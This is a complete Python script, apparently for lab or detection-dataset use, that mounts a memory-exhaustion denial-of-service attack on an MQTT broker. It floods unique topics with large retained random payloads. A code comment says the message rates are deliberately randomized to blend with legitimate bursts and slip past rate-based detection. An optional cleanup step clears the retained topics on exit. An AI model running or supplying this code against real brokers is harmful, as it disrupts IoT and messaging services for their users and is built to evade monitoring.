import argparse
import os
import random
import string
import time
import paho.mqtt.client as mqtt

DEFAULT_BROKER = os.environ.get("MQTT_BROKER", "127.0.0.1")
DEFAULT_PORT = int(os.environ.get("MQTT_PORT", "1883"))


def main():
    parser = argparse.ArgumentParser(
        description="MQTT Broker Memory Exhaustion Attack (retained large payloads on unique topics) with automatic cleanup."
    )
    parser.add_argument("--broker", type=str, default=DEFAULT_BROKER, help="MQTT broker host (or set MQTT_BROKER)")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="MQTT broker port (or set MQTT_PORT)")
    parser.add_argument("--no-cleanup", action="store_true", help="Skip clearing retained topics on exit")
    args = parser.parse_args()

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="memory_attacker")
    client.connect(args.broker, args.port, 60)
    client.loop_start()

    created_topics = set()
    slot_id = 0
    print("MQTT Memory Exhaustion attack started (retained large payloads)... Press Ctrl+C to stop.", flush=True)

    try:
        while True:
            # Moderate/low rate (10-30 msg/s) overlapping legitimate burst rates so rate-only thresholds cannot separate it;
            # large 4-14 KB retained payloads on unique topics steadily grow Mosquitto broker RAM.
            rate = random.uniform(12.0, 28.0)
            phase_end = time.time() + random.uniform(4.0, 8.0)
            while time.time() < phase_end:
                slot_id += 1
                topic = f"home/mem_attack/slot_{slot_id}"
                payload_size = random.randint(4096, 14336)  # 4 KB - 14 KB
                payload = "".join(random.choices(string.ascii_letters + string.digits, k=payload_size))
                client.publish(topic, payload, qos=0, retain=True)
                created_topics.add(topic)
                time.sleep(max(0.015, (1.0 / rate) * random.uniform(0.7, 1.3)))
    except KeyboardInterrupt:
        print("\nMemory attack stopped.", flush=True)
    finally:
        if not args.no_cleanup and created_topics:
            print(f"Cleaning up {len(created_topics)} retained attack topics from broker...", flush=True)
            for t in created_topics:
                client.publish(t, b"", qos=0, retain=True)
            time.sleep(0.8)
            print("Retained topics cleared.", flush=True)
        client.loop_stop()
        client.disconnect()


if __name__ == "__main__":
    main()
